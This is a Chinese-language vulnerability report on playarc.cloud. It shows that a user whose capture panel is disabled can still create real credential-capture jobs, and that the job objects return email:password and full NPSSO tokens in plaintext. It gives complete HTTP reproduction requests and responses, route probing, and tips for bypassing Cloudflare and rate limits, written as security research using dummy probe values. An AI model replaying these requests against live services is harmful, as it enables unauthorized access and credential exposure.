# playarc.cloud /api/jobs 逐 panel 授权缺口（panels.capture=false 仍可建真实抓号任务 + job 对象明文回吐 email:pass 与完整 NPSSO）

## 一、原理与危害形态

该平台（ASP.NET Core / PS5WebKit）把后台拆成多个「panel」，`GET /api/admin/me` 一次性下发当前会话的权限位：

```json
{"isOwner":false,"isAdmin":false,"isProvider":false,"marketStaff":false,
 "panels":{"structureCurrent":true,"capture":false,"wiki":false,"funds":false,
           "sharedVaults":0,"otp":false,"admin":false,"shop":false,
           "account":true,"accountStorage":false}}
```

`panels.capture` 是抓号（capture）工具链的开关，前端据此渲染菜单。**但服务端在 `/api/jobs`
这条执行面路由上没有做同样的判定**：

- `panels.capture=false`、`isAdmin=false` 的普通 User 仍可 `POST /api/jobs` 建立真实抓号任务；
- 服务端会按请求体里提供的 NPSSO **真实出站**请求索尼 OAuth 端点（回包里能看到上游原文）；
- `GET /api/jobs/{id}` 把 `email:pass`（`account` 字段）与**完整 64 位 NPSSO 明文**下发，
  而同一响应里已经存在 `npssoHint` 掩码字段 —— 说明原文明文不该出现在该对象上。

危害形态不是「读到别人的账号」，而是：
1. 被服务端显式关闭的执行能力（真实抓号流水线 + 对外发起认证请求）对最低权用户开放；
2. 凭据明文落库/回吐：job 对象长期保存并反复回吐完整 NPSSO 与 email:pass，
   一旦 jobId 归属校验被证有缺口，等价于批量导出 PSN 账号。

同类判据适用于任何「/me 或 /api/me 回吐 `panels{...}` / `permissions{...}` 布尔位」的自研平台：
**权限位很可能只在前端生效**，必须逐个 panel 的读写路由、逐个执行面入口复测。

## 二、前置条件

1. 一个已注册普通账号的会话 Cookie `ps5webkit_admin`（注册 = 匿名邮箱 + 邮件验证，无需审核）；
   该账号 `/api/admin/me` 的 `panels.capture=false`、`isAdmin=false`、`role=User`。
2. 请求带同源头：`Origin: https://<host>`，写面再加 `Referer: https://<host>/`。
3. 通道：`curl -k --noproxy '*'`；可 `--resolve <host>:443:<源站IP>` 直连源站，也可走 Cloudflare
   （两处响应同形）。逐请求间隔 ≥1.2s，CF 边缘高频会直接断 TLS（HTTP 000）。
4. 探测用自造串（例如 `probe@example.com` + 64 位 `A`），不要投入真实凭据。

## 三、复现步骤

### 0) 判据锚点：确认自己是低权、capture 面板被关闭

```http
GET /api/admin/me HTTP/1.1
Host: playarc.cloud
Cookie: ps5webkit_admin=<REDACTED>; ps.country=IR
```

```
HTTP 200 / 244B
{"isOwner":false,"isAdmin":false,"isProvider":false,"marketStaff":false,
 "panels":{"structureCurrent":true,"capture":false,"wiki":false,"funds":false,
           "sharedVaults":0,"otp":false,"admin":false,"shop":false,
           "account":true,"accountStorage":false}}
```

若这里是 `capture=true` 或 `isAdmin=true`，本条判据不成立（属正常授权）。

### 1) 阴性基线：零 Cookie 必须被门拦住

```http
GET /api/jobs HTTP/1.1
Host: playarc.cloud
```

```
HTTP 401 / 102B
{"status":"DENIED","message":"Missing or invalid API key. Send header X-Api-Key, or body \"apiKey\"."}
```

同理 `GET /api/jobs/<真实id>` 零 Cookie 也是 401/102B；只带 auth 域 `__Host-openproof-session`
两条同样是 401/102B。**这一步是必需的**：它把「公开端点」和「会话打开的授权缺口」分开。

### 2) 主判据：低权会话建出真实任务

```http
POST /api/jobs HTTP/1.1
Host: playarc.cloud
Cookie: ps5webkit_admin=<REDACTED>; ps.country=IR
Content-Type: application/json
Origin: https://playarc.cloud
Referer: https://playarc.cloud/

{"accounts":[{"email":"probe@example.com","account":"probe@example.com:p","npsso":"AAAA...(64位)"}],
 "concurrency":2,"retryCount":3,"stopAfter":0,"useProxy":false,"autoTwoStep":true,
 "changeMail":false,"captureFortnite":false,"autoRemintNpsso":false,
 "fortniteAutoRemint":false,"saveToVault":false}
```

```
HTTP 200 / 804B
{"id":"85699a4fcf60","status":"running",
 "counts":{"total":1,"pending":1,...},
 "items":[{"index":0,"email":"probe@example.com","account":"probe@example.com:p",
           "npsso":"AAAA...(64 位明文)","npssoHint":"...AAAAAA","status":"pending"}]}
```

### 3) 字段级反证：证明不是「统一拦截壳」

| 请求体 | 响应 |
|---|---|
| `{}` | 400 / 76B `{"status":"BAD_REQUEST","message":"No valid accounts (need email:password)"}` |
| `{"accounts":[]}` | 400 / 76B 同上 |
| `email:pass` 但无 `npsso` | 400 / 111B `No valid accounts (need email:password + NPSSO, or enable autoRemintNpsso)` |

三者与前端 `capture_app.js` 的 `createJob()` 契约（`accounts[].email/account/npsso/secretKey/backupCode`）
逐字对应，说明服务端把请求体真正解析成了业务对象，而不是无差别拦截。

### 4) 阳性：服务端真实执行（关键证据）

等约 10s 后读任务：

```http
GET /api/jobs/85699a4fcf60 HTTP/1.1
Host: playarc.cloud
Cookie: ps5webkit_admin=<REDACTED>; ps.country=IR
Accept: application/json
```

```
HTTP 200 / 1151B
{"options":{...},
 "items":[{"index":0,"email":"probe@example.com","account":"probe@example.com:p",
   "npsso":"AAAA...(64 位明文)","npssoHint":"...AAAAAA",
   "status":"CAPTURE_ERROR",
   "message":"CAPTURE_ERROR|oauth_id_token_missing|<HTML><HEAD> <TITLE>Access Denied</TITLE></HEAD><BODY>
    <H1>Access Denied</H1> You don't have permission to access
    \"http&#58;&#47;&#47;auth&#46;api&#46;sonyentertainmentnetwork&#46;com&#47;2&#46;0&#47;oauth&#47;token\"
    | NPSSO: AAAA..."}],
 "status":"completed"}
```

判据有两个不可替代的点：
1. `message` 里是**上游 Sony 的真实回包原文**（`Access Denied` + 目标 URL），不是固定占位文案
   → 流水线真实、服务端确实按我方 NPSSO 出站；
2. 同响应中 `npsso` 是 64 位明文、`npssoHint` 是掩码 → 明文下发属实现遗漏而非产品设计。

### 5) 列表面与方法/子路由矩阵

```
GET /api/jobs                                      → 200 / 312B（仅本账号 1 条摘要：id/createdAt/updatedAt/status/counts）
GET /api/jobs?take=100                             → 200 / 312B 逐字节相同
GET /api/jobs?skip=0 / ?user=all / ?all=1 / ?status=completed / 四者组合 → 全部同上（零分叉）
GET /api/jobs/<不存在的id>                          → 404 / 162B RFC9110 problem+json
                                                    （{"title":"Not Found","status":404,"traceId":...}），与真实 id 的 200 可分
GET /api/jobs/{id}/events|items|results|output|export|download|accounts|report|zip|files|log|logs
                                                   → 404 / 0B（路由不存在）
GET /api/jobs/{id}/cancel|resume|retry-failed       → 405 / 0B allow:POST（真实写路由，POST-only）
```

**结论**：job 的凭据字段只在 job 对象本身里，没有独立导出面；`take/skip/user/all/status`
全被忽略（零分叉），不要把这些参数当成越权读取的判据。

### 6) 鉴权三态对照（证明请求由主站会话打开）

| 凭据 | GET /api/jobs | GET /api/jobs/{id} |
|---|---|---|
| 零 Cookie | 401 / 102B | 401 / 102B |
| 仅 auth 域 `__Host-openproof-session` | 401 / 102B | 401 / 102B |
| `ps5webkit_admin`（panels.capture=false） | 200 / 312B | 200 / 1151B |

## 四、判据（三条同时成立才算过）

1. 锚点：同一会话 `/api/admin/me` 明确 `panels.capture=false` 且 `isAdmin=false`；
2. 该会话 `POST /api/jobs` 返回 200 + 真实 jobId，且后续 job 的 `message` 带上游真实回包
   （证明真实执行，而不是 mock）；
3. job 对象里 `npsso` 为完整明文且 `account` 含 `email:pass`，同响应存在掩码字段 `npssoHint`。

## 五、边界（未夸大，必须一起写）

- 本轮**未建立第二个真实账号**（手上两个 cookie 经 `/api/account-me/profile` 返回同一 identity），
  故「他人 jobId 是否可读」**未验证**，不宣称 IDOR 成立。该轴应作为下一条意图优先验证。
- 未取得任何他人 email/password/NPSSO/OTP；明文泄露对象是本会话自己投入的探测串。
- `capture/settings` 实测仍 `{"status":"EMPTY","exists":false}`（代理池空），非本会话写入。
- `GET /api/boomlify/quota` → 400/38B `{"ok":false,"error":"missing_api_key"}`，说明该会话无 boomlify key，
  这也是 `/api/v1/psn/npsso/mint` 始终停在字段级 400、从不签发 sessionId 的直接原因（不是本条判据失败）。

## 六、证伪条件（出现任一即本条不成立）

1. 零 Cookie 下 `POST /api/jobs` 返回 200（则是公开端点，性质重判）；
2. 一个 `panels.capture=true` 的账号与本会话对 `/api/jobs` 行为不同（则 panel 校验存在，只是判据选错）；
3. job items 里 `npsso`/`account` 以掩码形式返回（则无明文存储问题）；
4. 建 job 后服务端零出站、`message` 为固定占位文案（则流水线是 mock，非真实执行）。

实测四条均未出现。

## 七、定级依据（medium）

- 不是 high：本轮未读到他人凭据，也未把 job 变成交付给验证者的可用 PSN 会话
  （上游 Sony 反而拒绝了本出口，返回 Access Denied）。
- 不是 low：`panels.capture=false` 的普通 User（注册 = 匿名邮箱 + 邮件验证）即可让服务端
  按其提供的 NPSSO 建立真实抓号任务并驱动真实出站请求，属越过逐 panel 授权的**执行能力**
  而非展示面；且 job 对象把 email:pass 与完整 64 位 NPSSO **明文**下发，
  一旦 jobId 归属校验被证有缺口，等价于批量导出他人 PSN 账号 —— 该维仍开放。

## 八、常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 401 / 102B `DENIED` | 没带会话或 Cookie 失效；先重跑步骤 0 确认 `/api/admin/me` 200 |
| 400 / 76B `No valid accounts (need email:password)` | body 缺 `accounts` 或数组为空 |
| 400 / 111B `need email:password + NPSSO` | 只有 email:pass；补 `npsso` 或开 `autoRemintNpsso`（后者需 boomlify key） |
| 404 / 0B 且无 body | 打到了不存在的子路由（如 `/export`、`/items`）；真实写路由只有 cancel/resume/retry-failed（POST） |
| 404 / 162B problem+json | jobId 不存在或不属于任何 job；这是「不存在」基线与真实 200 的分界 |
| 405 / 0B `allow: POST` | 用了 GET 建任务；`POST /api/jobs` 才是写面 |
| HTTP 000 | CF 边缘断 TLS（限速）；放慢到 ≥3s 或 `--resolve` 走源站直连 |
| `status=CAPTURE_ERROR` 但 message 无上游原文 | 可能是代理/网络被拦；检查是否经过本机 mitm 代理（必须 `--noproxy '*'`） |

## 九、可迁移判据

1. 见到 `/api/me`、`/api/admin/me` 回吐 `panels{...}` / `permissions{...}` 布尔位时，
   先取一份关闭态快照（锚点），再对**每个 panel 的读写路由和执行面入口**分别测：
   前端菜单消失 ≠ 服务端拒绝。
2. 判据永远是「**同一会话**：锚点说没有权限 + 目标路由 200 且产出真实业务对象」，
   两者缺一不可；必须再加一条**零凭据基线**，否则容易把「公开工具」误判成本漏洞。
3. 任务/作业型接口（jobs/tasks/runs）要额外测三件事：
   建任务是否真执行（看服务端出站证据而非只看 200）、job 读面是否明文回吐凭据、
   子路由里是否藏着导出/下载面（先打不存在路径取 404 形状做对照）。
4. 同一响应里同时存在掩码字段（`*Hint`）与明文字段，是「明文下发属遗漏」的最强证据。

## 十、关联条目

- 同源同根因的另一执行面：`playarc-panel-flag-capture-sorter-authz-missing`（kb#1076）
  —— `panels.capture=false` 在 `/api/sorter/{run,run-file,file}` 上同样未生效并明文导出 email:pass:NPSSO/Secret Key。
  两条互为旁证：该平台把「按 panel 授权」只做在前端，需逐面板、逐路由穷举。
- 同目标相关：`playarc-capture-ssr-anon-exec-npsso`（kb#941，/capture/ SSR 匿名执行）。